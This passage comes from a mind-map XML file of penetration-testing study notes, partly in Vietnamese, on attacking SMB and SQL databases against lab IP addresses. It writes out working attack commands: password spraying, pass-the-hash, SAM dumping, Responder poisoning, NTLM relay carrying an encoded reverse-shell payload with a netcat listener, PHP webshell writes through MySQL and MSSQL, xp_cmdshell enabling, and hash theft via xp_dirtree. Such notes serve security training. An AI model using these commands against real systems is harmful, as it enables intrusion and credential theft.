<node TEXT="Enum4linux" FOLDED="true" ID="ID_1170145313" CREATED="1793171867652" MODIFIED="1793171869227">
<node TEXT="./enum4linux-ng.py 10.10.11.45 -A -C" ID="ID_1747459822" CREATED="1793171904523" MODIFIED="1793171906043"/>
</node>
</node>
</node>
</node>
<node TEXT="Protocol Specifics Attacks" FOLDED="true" ID="ID_1015322186" CREATED="1793172043342" MODIFIED="1793172045084">
<node TEXT="Brute Forcing and Password Spray" FOLDED="true" ID="ID_96792438" CREATED="1793172268308" MODIFIED="1793172559340">
<node TEXT="Password Spray" FOLDED="true" ID="ID_1009511829" CREATED="1793172488881" MODIFIED="1793172495672">
<node TEXT="CrackMapExec        " FOLDED="true" ID="ID_1313080644" CREATED="1793172496737" MODIFIED="1793172551462">
<node TEXT=" -p specify a password " ID="ID_801390222" CREATED="1793172521540" MODIFIED="1793172537525"/>
<node TEXT="-u specify a file with a user list  " ID="ID_167031841" CREATED="1793172552860" MODIFIED="1793172554523"/>
<node TEXT="crackmapexec smb 10.10.110.17 -u /tmp/userlist.txt -p &apos;Company01!&apos; --local-auth" ID="ID_1211243232" CREATED="1793172594888" MODIFIED="1793172596495"/>
<node TEXT="By default will exit after a successful login is found. Using the --continue-on-success flag will continue spraying even after a valid password is found." ID="ID_39114010" CREATED="1793172702250" MODIFIED="1793172715479"/>
<node TEXT="--local-auth  needed if target non-domain joined computer (aka not in active directory)" ID="ID_576013911" CREATED="1793172741819" MODIFIED="1793172809174"/>
</node>
</node>
<node TEXT="Brute Forcing" FOLDED="true" ID="ID_1860027862" CREATED="1793172563651" MODIFIED="1793172572304">
<node TEXT="Not recommended" ID="ID_666040724" CREATED="1793172575035" MODIFIED="1793172579089"/>
</node>
</node>
<node TEXT="Remote Code Execution (RCE)" FOLDED="true" ID="ID_110753076" CREATED="1793172833867" MODIFIED="1793173124408">
<node TEXT="PsExec" FOLDED="true" ID="ID_1577168986" CREATED="1793173044810" MODIFIED="1793173585308">
<node TEXT="a tool that lets us execute processes on other systems, complete with full interactivity for console applications, without having to install client software manually" ID="ID_591523989" CREATED="1793173593474" MODIFIED="1793173594453"/>
<node TEXT="works because it has a Windows service image inside of its executable. It takes this service and deploys it to the admin$ share (by default) on the remote machine. It then uses the DCE/RPC interface over SMB to access the Windows Service Control Manager API. Next, it starts the PSExec service on the remote machine. The PSExec service then creates a named pipe that can send commands to the system." ID="ID_84895070" CREATED="1793173604770" MODIFIED="1793173606200"/>
<node TEXT="implementations" FOLDED="true" ID="ID_753482995" CREATED="1793173703964" MODIFIED="1793173705609">
<node TEXT="Impacket PsExec - Python PsExec like functionality example using RemComSvc." FOLDED="true" ID="ID_368915484" CREATED="1793173717671" MODIFIED="1793173833946">
<node TEXT="impacket-psexec administrator:&apos;Password123!&apos;@10.10.110.17" ID="ID_1826741824" CREATED="1793174006399" MODIFIED="1793174008278"/>
</node>
<node TEXT="Impacket SMBExec - A similar approach to PsExec without using RemComSvc. The technique is described here. This implementation goes one step further, instantiating a local SMB server to receive the output of the commands. This is useful when the target machine does NOT have a writeable share available." ID="ID_1317556736" CREATED="1793173741185" MODIFIED="1793173754368"/>
<node TEXT="Impacket atexec - This example executes a command on the target machine through the Task Scheduler service and returns the output of the executed command." ID="ID_1066763569" CREATED="1793173765689" MODIFIED="1793173768387"/>
<node TEXT="CrackMapExec - includes an implementation of smbexec and atexec." FOLDED="true" ID="ID_918789097" CREATED="1793173776315" MODIFIED="1793173777983">
<node TEXT="Can run a command on multiples host at a time" ID="ID_1384554446" CREATED="1793174085777" MODIFIED="1793174102713"/>
<node TEXT="-u username" ID="ID_426897055" CREATED="1793174090650" MODIFIED="1793174123197"/>
<node TEXT="-p password" ID="ID_774886931" CREATED="1793174124179" MODIFIED="1793174127772"/>
<node TEXT="-x run cmd commands " ID="ID_1155609021" CREATED="1793174152069" MODIFIED="1793174164188"/>
<node TEXT="-X run PowerShell commands" ID="ID_393565052" CREATED="1793174155474" MODIFIED="1793174176374"/>
<node TEXT="crackmapexec smb 10.10.110.17 -u Administrator -p &apos;Password123!&apos; -x &apos;whoami&apos; --exec-method smbexec" ID="ID_706906237" CREATED="1793174205175" MODIFIED="1793174206717"/>
<node TEXT="Note: If the--exec-method is not defined, CrackMapExec will try to execute the atexec method, if it fails you can try to specify the --exec-method smbexec" ID="ID_1586338947" CREATED="1793174223103" MODIFIED="1793174224775"/>
</node>
<node TEXT="Metasploit PsExec - Ruby PsExec implementation." ID="ID_17164186" CREATED="1793173785312" MODIFIED="1793173786796"/>
</node>
</node>
</node>
<node TEXT="Enumerating Logged-on Users" FOLDED="true" ID="ID_176176495" CREATED="1793174478598" MODIFIED="1793174479564">
<node TEXT="crackmapexec smb 10.10.110.0/24 -u administrator -p &apos;Password123!&apos; --loggedon-users" ID="ID_1349294794" CREATED="1793175059921" MODIFIED="1793175061264"/>
</node>
<node TEXT="Extract Hashes from SAM Database" FOLDED="true" ID="ID_14399791" CREATED="1793175079464" MODIFIED="1793175082264">
<node TEXT="crackmapexec smb 10.10.110.17 -u administrator -p &apos;Password123!&apos; --sam " ID="ID_1161637693" CREATED="1793175211476" MODIFIED="1793175212927"/>
</node>
<node TEXT="Pass-the-Hash (PtH)" FOLDED="true" ID="ID_754037190" CREATED="1793175332201" MODIFIED="1793175334126">
<node TEXT="crackmapexec smb 10.10.110.17 -u Administrator -H 2B576ACBE6BCFDA7294D6BD18041B8FE" ID="ID_1781344042" CREATED="1793175370645" MODIFIED="1793175371945"/>
</node>
<node TEXT="Forced Authentication Attacks" FOLDED="true" ID="ID_771523177" CREATED="1793175611987" MODIFIED="1793175613317">
<node TEXT="Responder" FOLDED="true" ID="ID_16718480" CREATED="1793175671475" MODIFIED="1793175672488">
<node TEXT="abuse the SMB protocol by creating a fake SMB Server to capture users&apos; NetNTLM v1/v2 hashes." ID="ID_464168460" CREATED="1793175692399" MODIFIED="1793175693899"/>
<node TEXT="create a fake SMB server using the Responder default configuration:" FOLDED="true" ID="ID_1728829249" CREATED="1793175750419" MODIFIED="1793175776758">
<node TEXT="responder -I &lt;interface name&gt;" ID="ID_585020172" CREATED="1793175777444" MODIFIED="1793175778364"/>
<node TEXT="Example: sudo responder -I ens33" ID="ID_1082727220" CREATED="1793178306067" MODIFIED="1793178316119"/>
</node>
<node TEXT="When a user or a system tries to perform a Name Resolution (NR), a series of procedures are conducted by a machine to retrieve a host&apos;s IP address by its hostname. On Windows machines, the procedure will roughly be as follows:" FOLDED="true" ID="ID_1172914483" CREATED="1793175910747" MODIFIED="1793175991234">
<node TEXT="The hostname file share&apos;s IP address is required." ID="ID_1642434408" CREATED="1793176001752" MODIFIED="1793176003803"/>
<node TEXT="The local host file (C:\Windows\System32\Drivers\etc\hosts) will be checked for suitable records." ID="ID_1017095092" CREATED="1793176011289" MODIFIED="1793176011929"/>
<node TEXT="If no records are found, the machine switches to the local DNS cache, which keeps track of recently resolved names." ID="ID_996893903" CREATED="1793176019447" MODIFIED="1793176020328"/>
<node TEXT="Is there no local DNS record? A query will be sent to the DNS server that has been configured." ID="ID_1219400327" CREATED="1793176029308" MODIFIED="1793176030031"/>
<node TEXT="If all else fails, the machine will issue a multicast query, requesting the IP address of the file share from other machines on the network." ID="ID_1910998696" CREATED="1793176038400" MODIFIED="1793176039085"/>
<node TEXT="Suppose a user mistyped a shared folder&apos;s name \\mysharefoder\ instead of \\mysharedfolder\. In that case, all name resolutions will fail because the name does not exist, and the machine will send a multicast query to all devices on the network, including us running our fake SMB server. This is a problem because no measures are taken to verify the integrity of the responses. Attackers can take advantage of this mechanism by listening in on such queries and spoofing responses, leading the victim to believe malicious servers are trustworthy. This trust is usually used to steal credentials." ID="ID_1823067981" CREATED="1793176132888" MODIFIED="1793178007550"/>
<node TEXT="1. Local Cache / Hosts file: Kiểm tra xem chính nó có nhớ IP của tên đó không. 2. DNS Server: Hỏi trực tiếp máy chủ DNS của công ty (Active Directory Domain Controller). 3. LLMNR / NBT-NS (Broadcast): Chỉ khi DNS Server lắc đầu trả lời &quot;Không tìm thấy tên này&quot; (NXDOMAIN), Windows mới bí quá hóa liều, phát tán tin nhắn Broadcast ra toàn mạng để hỏi. =&gt; Không thể nhận vơ tên thật" ID="ID_1451372742" CREATED="1793177983670" MODIFIED="1793178078074"/>
<node TEXT="SMB relay: chỉ hoạt động ở hệ thống cũ (ro windows mới có chữ ký số)" ID="ID_1286026738" CREATED="1793178010377" MODIFIED="1793178037598"/>
</node>
<node TEXT="captured credentials can be cracked using hashcat or relayed to a remote host to complete the authentication and impersonate the user" FOLDED="true" ID="ID_132068328" CREATED="1793178713209" MODIFIED="1793178714297">
<node TEXT="hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt" ID="ID_1495521013" CREATED="1793178762188" MODIFIED="1793178763511"/>
</node>
<node TEXT="All saved Hashes are located in Responder&apos;s logs directory (/usr/share/responder/logs/)." ID="ID_1346088600" CREATED="1793178738306" MODIFIED="1793178739942"/>
<node TEXT="Note: If you notice multiples hashes for one account this is because NTLMv2 utilizes both a client-side and server-side challenge that is randomized for each interaction. This makes it so the resulting hashes that are sent are salted with a randomized string of numbers. This is why the hashes don&apos;t match but still represent the same password." FOLDED="true" ID="ID_650037144" CREATED="1793179175319" MODIFIED="1793179433520">
<node TEXT="Tuy nhiên, vì salt nằm lộ thiên, hacker vẫn có thể crack được.. " ID="ID_980942482" CREATED="1793179178838" MODIFIED="1793179829127"/>
<node TEXT="client challenge ở NTLMv2 chỉ để ngăn tấn công pass the hass nhưng vẫn có thể tấn công crack password và thậm chí tấn công relay bằng impacket-ntlmrelayx" ID="ID_38759171" CREATED="1793179835113" MODIFIED="1793180179194"/>
</node>
<node TEXT="If we cannot crack the hash, we can potentially relay the captured hash to another machine using impacket-ntlmrelayx or Responder MultiRelay.py. Let us see an example using impacket-ntlmrelayx." FOLDED="true" ID="ID_1356740066" CREATED="1793180296939" MODIFIED="1793180298843">
<node TEXT="First, we need to set SMB to OFF in our responder configuration file (/etc/responder/Responder.conf)" ID="ID_1050573140" CREATED="1793180331973" MODIFIED="1793180333917"/>
<node TEXT="Then we execute impacket-ntlmrelayx with the option --no-http-server, -smb2support, and the target machine with the option -t. By default, impacket-ntlmrelayx will dump the SAM database, but we can execute commands by adding the option -c" FOLDED="true" ID="ID_969014412" CREATED="1793180485004" MODIFIED="1793180486396">
<node TEXT="impacket-ntlmrelayx --no-http-server -smb2support -t 10.10.110.146" ID="ID_375815607" CREATED="1793180504995" MODIFIED="1793180507040"/>
</node>
<node TEXT="We can create a PowerShell reverse shell using https://www.revshells.com/" FOLDED="true" ID="ID_1656541612" CREATED="1793180837313" MODIFIED="1793180838190">
<node TEXT="impacket-ntlmrelayx --no-http-server -smb2support -t 192.168.220.146 -c &apos;powershell -e uAEMAbABvAHMAZQAoACkA...&apos;" ID="ID_1524206401" CREATED="1793180851704" MODIFIED="1793180896653"/>
</node>
<node TEXT="Once the victim authenticates to our server, we poison the response and make it execute our command to obtain a reverse shell. Remember to listen" FOLDED="true" ID="ID_984310481" CREATED="1793181136518" MODIFIED="1793181196456">
<node TEXT="nc -lvnp 9001" ID="ID_1894653143" CREATED="1793181166601" MODIFIED="1793181167884"/>
</node>
</node>
</node>
</node>
</node>
<node TEXT="SMBGhost (CVE-2020-0796)" FOLDED="true" ID="ID_167492763" CREATED="1793246589213" MODIFIED="1793246611188">
<node TEXT="The vulnerability occurs while processing a malformed compressed message after the Negotiate Protocol Responses. If the SMB server allows requests (over TCP/445), compression is generally supported, where the server and client set the terms of communication before the client sends any more data. Suppose the data transmitted exceeds the integer variable limits due to the excessive amount of data. In that case, these parts are written into the buffer, which leads to the overwriting of the subsequent CPU instructions and interrupts the process&apos;s normal or planned execution. These data sets can be structured so that the overwritten instructions are replaced with our own ones, and thus we force the CPU (and hence also the process) to perform other tasks and instructions." ID="ID_674585449" CREATED="1793247488731" MODIFIED="1793247490881"/>
</node>
</node>
<node TEXT="Attacking SQL Databases" POSITION="bottom_or_right" ID="ID_396450726" CREATED="1793256532156" MODIFIED="1793256533269">
<node TEXT="Enumeration" FOLDED="true" ID="ID_1111918506" CREATED="1793256573657" MODIFIED="1793256627861">
<node TEXT="By default, MSSQL uses ports TCP/1433 and UDP/1434, and MySQL uses TCP/3306. However, when MSSQL operates in a &quot;hidden&quot; mode, it uses the TCP/2433 port" ID="ID_537248404" CREATED="1793256629850" MODIFIED="1793256630663"/>
<node TEXT="nmap -Pn -sV -sC -p1433 10.10.10.125" ID="ID_398553433" CREATED="1793256674570" MODIFIED="1793256686938"/>
</node>
<node TEXT="Authentication Mechanisms" FOLDED="true" ID="ID_1030321919" CREATED="1793256749758" MODIFIED="1793256750428">
<node TEXT="MSSQL" FOLDED="true" ID="ID_1119488123" CREATED="1793256777323" MODIFIED="1793257072676">
<node TEXT="Windows authentication mode" FOLDED="true" ID="ID_1929239434" CREATED="1793256811128" MODIFIED="1793256812775">
<node TEXT="default, often referred to as integrated security because the SQL Server security model is tightly integrated with Windows/Active Directory. Specific Windows user and group accounts are trusted to log in to SQL Server. Windows users who have already been authenticated do not have to present additional credentials." ID="ID_129696840" CREATED="1793256948400" MODIFIED="1793256949666"/>
</node>
<node TEXT="Mixed mode" FOLDED="true" ID="ID_1917327181" CREATED="1793256818474" MODIFIED="1793256818881">
<node TEXT="supports authentication by Windows/Active Directory accounts and SQL Server. Username and password pairs are maintained within SQL Server." ID="ID_1281086364" CREATED="1793257031402" MODIFIED="1793257032854"/>
</node>
</node>
<node TEXT="MySQL" FOLDED="true" ID="ID_759321623" CREATED="1793257074025" MODIFIED="1793257074744">
<node TEXT="username and password" ID="ID_476093035" CREATED="1793257092594" MODIFIED="1793257093224"/>
<node TEXT="Windows authentication (a plugin is required)" ID="ID_988791617" CREATED="1793257104823" MODIFIED="1793257105127"/>
</node>
</node>
<node TEXT="Misconfigurations" FOLDED="true" ID="ID_399693366" CREATED="1793257368574" MODIFIED="1793257369526">
<node TEXT="anonymous access is enabled, a user without a password is configured, or any user, group, or machine is allowed to access the SQL Server." ID="ID_1771864131" CREATED="1793257382973" MODIFIED="1793257383596"/>
</node>
<node TEXT="Protocol Specific Attacks" FOLDED="true" ID="ID_1996542347" CREATED="1793257542534" MODIFIED="1793257543196">
<node TEXT="Connecting to the SQL Server" FOLDED="true" ID="ID_1542129512" CREATED="1793257598680" MODIFIED="1793257634032">
<node TEXT="MySQL" FOLDED="true" ID="ID_1175329389" CREATED="1793257641295" MODIFIED="1793257643531">
<node TEXT="mysql -u julio -pPassword123 -h 10.129.20.13 " ID="ID_1770019597" CREATED="1793257644573" MODIFIED="1793257645182"/>
</node>
<node TEXT="MSSQL" FOLDED="true" ID="ID_1974907111" CREATED="1793257736914" MODIFIED="1793257740802">
<node TEXT="Sqlcmd" FOLDED="true" ID="ID_1857617434" CREATED="1793257741763" MODIFIED="1793257835686">
<node TEXT=" sqlcmd -S SRVMSSQL -U julio -P &apos;MyPassword!&apos; -y 30 -Y 30 " ID="ID_1814740219" CREATED="1793257792661" MODIFIED="1793257793271"/>
</node>
<node TEXT="sqsh" FOLDED="true" ID="ID_912876200" CREATED="1793257776355" MODIFIED="1793257781690">
<node TEXT="sqsh -S 10.129.203.7 -U julio -P &apos;MyPassword!&apos; -h" ID="ID_329052933" CREATED="1793257782228" MODIFIED="1793257783008"/>
<node TEXT="using sqsh we can use the parameters -h to disable headers and footers for a cleaner look." ID="ID_832725732" CREATED="1793257875689" MODIFIED="1793257876505"/>
</node>
<node TEXT="mssqlclient.py" FOLDED="true" ID="ID_7420115" CREATED="1793257819859" MODIFIED="1793257821338">
<node TEXT="mssqlclient.py -p 1433 julio@10.129.203.7" ID="ID_178356105" CREATED="1793257840002" MODIFIED="1793257841428"/>
</node>
</node>
</node>
<node TEXT="Using Windows Authentication: we need to specify the domain name or the hostname of the target machine" FOLDED="true" ID="ID_98498809" CREATED="1793258165996" MODIFIED="1793258183107">
<node TEXT="If we are targetting a local account, we can use SERVERNAME\\accountname or .\\accountname" ID="ID_1149563022" CREATED="1793258209268" MODIFIED="1793258209884"/>
<node TEXT="sqsh -S 10.129.203.7 -U .\\julio -P &apos;MyPassword!&apos; -h" FOLDED="true" ID="ID_62441621" CREATED="1793258218008" MODIFIED="1793258218717">
<node TEXT="IMPORTANT!!!" ID="ID_1898958716" CREATED="1793336125760" MODIFIED="1793336132330"/>
</node>
</node>
<node TEXT="SQL Default Databases" FOLDED="true" ID="ID_656103814" CREATED="1793258268233" MODIFIED="1793258269810">
<node TEXT="MySQL" FOLDED="true" ID="ID_1847572582" CREATED="1793258837279" MODIFIED="1793258838297">
<node TEXT="mysql - is the system database that contains tables that store information required by the MySQL server" ID="ID_1133221250" CREATED="1793258854981" MODIFIED="1793258856347"/>
<node TEXT="information_schema - provides access to database metadata" ID="ID_2779800" CREATED="1793258862892" MODIFIED="1793258863419"/>
<node TEXT="performance_schema - is a feature for monitoring MySQL Server execution at a low level" ID="ID_1787673703" CREATED="1793258869606" MODIFIED="1793258870100"/>
<node TEXT="sys - a set of objects that helps DBAs and developers interpret data collected by the Performance Schema" ID="ID_1452416114" CREATED="1793258875799" MODIFIED="1793258876426"/>
</node>
<node TEXT="MSSQL" FOLDED="true" ID="ID_296475575" CREATED="1793258942879" MODIFIED="1793258943375">
<node TEXT="master - keeps the information for an instance of SQL Server." ID="ID_1036165636" CREATED="1793258953450" MODIFIED="1793258954076"/>
<node TEXT="msdb - used by SQL Server Agent. " ID="ID_714375641" CREATED="1793258965675" MODIFIED="1793258966003"/>
<node TEXT="model - a template database copied for each new database." ID="ID_1374887699" CREATED="1793258974480" MODIFIED="1793258975085"/>
<node TEXT="resource - a read-only database that keeps system objects visible in every database on the server in sys schema." ID="ID_1575276829" CREATED="1793259025279" MODIFIED="1793259025645"/>
<node TEXT="tempdb - keeps temporary objects for SQL queries." ID="ID_1551266412" CREATED="1793259031335" MODIFIED="1793259032151"/>
</node>
</node>
<node TEXT="SQL Syntax" FOLDED="true" ID="ID_1046345149" CREATED="1793259066742" MODIFIED="1793259067287">
<node TEXT="Show Databases" FOLDED="true" ID="ID_1043399353" CREATED="1793259077036" MODIFIED="1793259078060">
<node TEXT="SHOW DATABASES" ID="ID_391883697" CREATED="1793259108981" MODIFIED="1793259109606"/>
<node TEXT="1&gt; SELECT name FROM sys.databases; 2&gt; go" ID="ID_1646598396" CREATED="1793337057935" MODIFIED="1793337058720"/>
</node>
<node TEXT="If we use sqlcmd, we will need to use GO after our query to execute the SQL syntax." ID="ID_1799455482" CREATED="1793259146051" MODIFIED="1793259147881"/>
<node TEXT="Select a Database" FOLDED="true" ID="ID_26460454" CREATED="1793259158437" MODIFIED="1793259159392">
<node TEXT="USE htbusers;" ID="ID_672000375" CREATED="1793259178675" MODIFIED="1793259179668"/>
</node>
<node TEXT="Show Tables" FOLDED="true" ID="ID_423707709" CREATED="1793259205152" MODIFIED="1793259207514">
<node TEXT="SHOW TABLES;" ID="ID_1398391594" CREATED="1793259208310" MODIFIED="1793259219666"/>
<node TEXT="1&gt; SELECT table_name FROM flagDB.INFORMATION_SCHEMA.TABLES                         2&gt; go       " ID="ID_1827652269" CREATED="1793337015579" MODIFIED="1793337016691"/>
</node>
</node>
</node>
<node TEXT="Execute Commands" FOLDED="true" ID="ID_223891681" CREATED="1793259473043" MODIFIED="1793259473815">
<node TEXT="MSSQL" FOLDED="true" ID="ID_407645792" CREATED="1793260086893" MODIFIED="1793260088631">
<node TEXT="xp_cmdshell " FOLDED="true" ID="ID_895482822" CREATED="1793260109525" MODIFIED="1793260110716">
<node TEXT="can be enabled and disabled by using the Policy-Based Management or by executing sp_configure" FOLDED="true" ID="ID_1311920640" CREATED="1793260221119" MODIFIED="1793260222543">
<node TEXT="-- To allow advanced options to be changed.   EXECUTE sp_configure &apos;show advanced options&apos;, 1 GO  -- To update the currently configured value for advanced options.   RECONFIGURE GO    -- To enable the feature.   EXECUTE sp_configure &apos;xp_cmdshell&apos;, 1 GO    -- To update the currently configured value for this feature.   RECONFIGURE GO" ID="ID_1389867346" CREATED="1793260314729" MODIFIED="1793260316777"/>
</node>
<node TEXT="The Windows process spawned by xp_cmdshell has the same security rights as the SQL Server service account" ID="ID_282538239" CREATED="1793260233977" MODIFIED="1793260235808"/>
<node TEXT="operates synchronously. Control is not returned to the caller until the command-shell command is completed" ID="ID_1863556334" CREATED="1793260251170" MODIFIED="1793260252645"/>
<node TEXT="xp_cmdshell &apos;whoami&apos;" ID="ID_1931579794" CREATED="1793260263416" MODIFIED="1793260264879"/>
</node>
<node TEXT="There are other methods to get command execution, such as adding extended stored procedures, CLR Assemblies, SQL Server Agent Jobs, and external scripts. " ID="ID_152212463" CREATED="1793260486732" MODIFIED="1793260488038"/>
</node>
<node TEXT="MySQL" FOLDED="true" ID="ID_1997390937" CREATED="1793260501775" MODIFIED="1793260504697">
<node TEXT="supports User Defined Functions which allows us to execute C/C++ code " ID="ID_895194343" CREATED="1793260505237" MODIFIED="1793260511535"/>
</node>
</node>
<node TEXT="Write Local Files" FOLDED="true" ID="ID_1750175057" CREATED="1793260877834" MODIFIED="1793260878784">
<node TEXT="MySQL" FOLDED="true" ID="ID_1660442968" CREATED="1793260882291" MODIFIED="1793260885077">
<node TEXT="does not have a stored procedure like xp_cmdshell, but we can achieve command execution if we write to a location in the file system that can execute our commands.  If we have the appropriate privileges, we can attempt to write a file using SELECT INTO OUTFILE in the webserver directory. Then we can browse to the location where the file is and execute our commands." ID="ID_480280274" CREATED="1793260925944" MODIFIED="1793261010894"/>
<node TEXT="SELECT &quot;&lt;?php echo shell_exec($_GET[&apos;c&apos;]);?&gt;&quot; INTO OUTFILE &apos;/var/www/html/webshell.php&apos;;" ID="ID_1879178346" CREATED="1793261040086" MODIFIED="1793261040798"/>
<node TEXT="In MySQL, a global system variable secure_file_priv limits the effect of data import and export operations, such as those performed by the LOAD DATA and SELECT … INTO OUTFILE statements and the LOAD_FILE() function. These operations are permitted only to users who have the FILE privilege." FOLDED="true" ID="ID_1119367814" CREATED="1793261564502" MODIFIED="1793262541384">
<node TEXT="If empty, the variable has no effect, which is not a secure setting." ID="ID_1753118663" CREATED="1793261910271" MODIFIED="1793261911447"/>
<node TEXT="If set to the name of a directory, the server limits import and export operations to work only with files in that directory. The directory must exist; the server does not create it." ID="ID_796441211" CREATED="1793261919658" MODIFIED="1793261920061"/>
<node TEXT="If set to NULL, the server disables import and export operations." ID="ID_1047409392" CREATED="1793261926824" MODIFIED="1793261927356"/>
<node TEXT=" To check, type: show variables like &quot;secure_file_priv&quot;;" ID="ID_878083743" CREATED="1793261940467" MODIFIED="1793261958486"/>
</node>
</node>
<node TEXT="MSSQL" FOLDED="true" ID="ID_1070954961" CREATED="1793262008488" MODIFIED="1793262012231">
<node TEXT=" need to enable Ole Automation Procedures, which requires admin privileges" FOLDED="true" ID="ID_1388255968" CREATED="1793262012915" MODIFIED="1793262013516">
<node TEXT="1&gt; sp_configure &apos;show advanced options&apos;, 1 2&gt; GO 3&gt; RECONFIGURE 4&gt; GO 5&gt; sp_configure &apos;Ole Automation Procedures&apos;, 1 6&gt; GO 7&gt; RECONFIGURE 8&gt; GO " ID="ID_458883203" CREATED="1793262118100" MODIFIED="1793262118849"/>
</node>
<node TEXT="Create and Write a File" FOLDED="true" ID="ID_120182039" CREATED="1793262133573" MODIFIED="1793263322834">
<node TEXT="1&gt; DECLARE @OLE INT" ID="ID_785152473" CREATED="1793262273749" MODIFIED="1793262275161"/>
<node TEXT="2&gt; DECLARE @FileID INT" ID="ID_1977109071" CREATED="1793262283619" MODIFIED="1793262284812"/>
<node TEXT="3&gt; EXECUTE sp_OACreate &apos;Scripting.FileSystemObject&apos;, @OLE OUT" ID="ID_1443945051" CREATED="1793262286053" MODIFIED="1793262297845"/>
<node TEXT="4&gt; EXECUTE sp_OAMethod @OLE, &apos;OpenTextFile&apos;, @FileID OUT, &apos;c:\inetpub\wwwroot\webshell.php&apos;, 8, 1" ID="ID_865610996" CREATED="1793262292821" MODIFIED="1793262315666"/>
<node TEXT="5&gt; EXECUTE sp_OAMethod @FileID, &apos;WriteLine&apos;, Null, &apos;&lt;?php echo shell_exec($_GET[&quot;c&quot;]);?&gt;&apos;" ID="ID_1685658711" CREATED="1793262327307" MODIFIED="1793262327963"/>
<node TEXT="6&gt; EXECUTE sp_OADestroy @FileID" ID="ID_1808812391" CREATED="1793262334545" MODIFIED="1793262335485"/>
<node TEXT="7&gt; EXECUTE sp_OADestroy @OLE" ID="ID_1640942256" CREATED="1793262342561" MODIFIED="1793262343675"/>
<node TEXT="8&gt; GO" ID="ID_707875650" CREATED="1793262344550" MODIFIED="1793262349110"/>
</node>
</node>
</node>
<node TEXT="Read Local Files" FOLDED="true" ID="ID_1598368212" CREATED="1793262375543" MODIFIED="1793262376431">
<node TEXT="MSSQL" FOLDED="true" ID="ID_835457294" CREATED="1793262390216" MODIFIED="1793262391305">
<node TEXT="1&gt; SELECT * FROM OPENROWSET(BULK N&apos;C:/Windows/System32/drivers/etc/hosts&apos;, SINGLE_CLOB) AS Contents 2&gt; GO" ID="ID_284540181" CREATED="1793262403294" MODIFIED="1793262404505"/>
<node TEXT=" allows file read on any file in the operating system to which the account has read access" ID="ID_47324407" CREATED="1793262479717" MODIFIED="1793262529746"/>
</node>
<node TEXT="MySQL" FOLDED="true" ID="ID_1342809473" CREATED="1793262509267" MODIFIED="1793262513589">
<node TEXT="select LOAD_FILE(&quot;/etc/passwd&quot;);" ID="ID_1150537522" CREATED="1793262515621" MODIFIED="1793262517085"/>
<node TEXT="depends on secure_file_priv" ID="ID_1536103615" CREATED="1793262546091" MODIFIED="1793262571097"/>
</node>
</node>
<node TEXT="Capture MSSQL Service Hash (do dùng SMB để liệt kê cấu trúc thư mục local hoặc remote)" FOLDED="true" ID="ID_815088803" CREATED="1793263338727" MODIFIED="1793337325538">
<node TEXT="XP_DIRTREE Hash Stealing" FOLDED="true" ID="ID_58996695" CREATED="1793263596066" MODIFIED="1793263596783">
<node TEXT="1&gt; EXEC master..xp_dirtree &apos;\\10.10.110.17\share\&apos; 2&gt; GO" ID="ID_790173185" CREATED="1793264675844" MODIFIED="1793264676611"/>
</node>
<node TEXT="XP_SUBDIRS Hash Stealing" FOLDED="true" ID="ID_989610919" CREATED="1793263597628" MODIFIED="1793263604881">
<node TEXT="1&gt; EXEC master..xp_subdirs &apos;\\10.10.110.17\share\&apos; 2&gt; GO" ID="ID_1897095322" CREATED="1793264688805" MODIFIED="1793264690664"/>
</node>
<node TEXT="(start Responder or impacket-smbserver first)" FOLDED="true" ID="ID_926256095" CREATED="1793264829175" MODIFIED="1793264849832">
<node TEXT="Responder" FOLDED="true" ID="ID_592934252" CREATED="1793264989406" MODIFIED="1793264992512">
<node TEXT="sudo responder -I tun0" ID="ID_1859710721" CREATED="1793264993574" MODIFIED="1793264994496"/>
</node>
<node TEXT="impacket" FOLDED="true" ID="ID_1925138204" CREATED="1793265011250" MODIFIED="1793265014366">
<node TEXT="sudo impacket-smbserver share ./ -smb2support" ID="ID_1461002402" CREATED="1793265018060" MODIFIED="1793265019620"/>
</node>
</node>
<node TEXT="nhận được hash có 2 lựa chọn: Cracking: Thử đoán password để tìm plaintext password.    Relay: Chuyển tiếp quá trình xác thực NTLM đến một máy chủ khác." FOLDED="true" ID="ID_304750198" CREATED="1793337923660" MODIFIED="1793337937009">
<node TEXT="Relay" FOLDED="true" ID="ID_1294730878" CREATED="1793338043644" MODIFIED="1793338045801">
<node TEXT="Nếu tài khoản có Local Admin trên máy B, authentication được relay đến máy B có thể giúp attacker thực hiện hành động với quyền tương ứng. Không thể relay lại máy ban đầu (Microsoft đã vá các lỗ hổng cho phép attacker phản chiếu NTLM authentication trở lại chính máy đã khởi tạo authentication)" ID="ID_371162879" CREATED="1793338047238" MODIFIED="1793338149317"/>
</node>
<node TEXT="Craking" FOLDED="true" ID="ID_416993945" CREATED="1793338061101" MODIFIED="1793338062953">
<node TEXT="hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt" ID="ID_1393038763" CREATED="1793334746079" MODIFIED="1793334747179"/>
</node>
</node>
</node>
<node TEXT="Impersonate Existing Users with MSSQL" FOLDED="true" ID="ID_1515374301" CREATED="1793265075749" MODIFIED="1793265080002">
<node TEXT="SQL Server has a special permission, named IMPERSONATE, that allows the executing user to take on the permissions of another user or login until the context is reset or the session ends. [!!!]  can lead to privilege escalation in SQL Server." ID="ID_88435924" CREATED="1793265620540" MODIFIED="1793265656354"/>
<node TEXT="Identify Users that We Can Impersonate" FOLDED="true" ID="ID_388705743" CREATED="1793265758957" MODIFIED="1793265760148">
<node TEXT="1&gt; SELECT distinct b.name" ID="ID_1061392115" CREATED="1793265785328" MODIFIED="1793265786851"/>
<node TEXT="2&gt; FROM sys.server_permissions a" ID="ID_1698486377" CREATED="1793265792472" MODIFIED="1793265793258"/>
<node TEXT="3&gt; INNER JOIN sys.server_principals b" ID="ID_935994555" CREATED="1793265803917" MODIFIED="1793265812256"/>
<node TEXT="4&gt; ON a.grantor_principal_id = b.principal_id" ID="ID_1643602172" CREATED="1793265812894" MODIFIED="1793265823771"/>
<node TEXT="5&gt; WHERE a.permission_name = &apos;IMPERSONATE&apos;" ID="ID_390568326" CREATED="1793265829701" MODIFIED="1793265830709"/>
<node TEXT="6&gt; GO" ID="ID_808921187" CREATED="1793265836303" MODIFIED="1793265837858"/>
</node>
<node TEXT="Verifying our Current User and Role" FOLDED="true" ID="ID_263775764" CREATED="1793265909875" MODIFIED="1793265910553">
<node TEXT="1&gt; SELECT SYSTEM_USER" ID="ID_530819412" CREATED="1793265918848" MODIFIED="1793265919410"/>
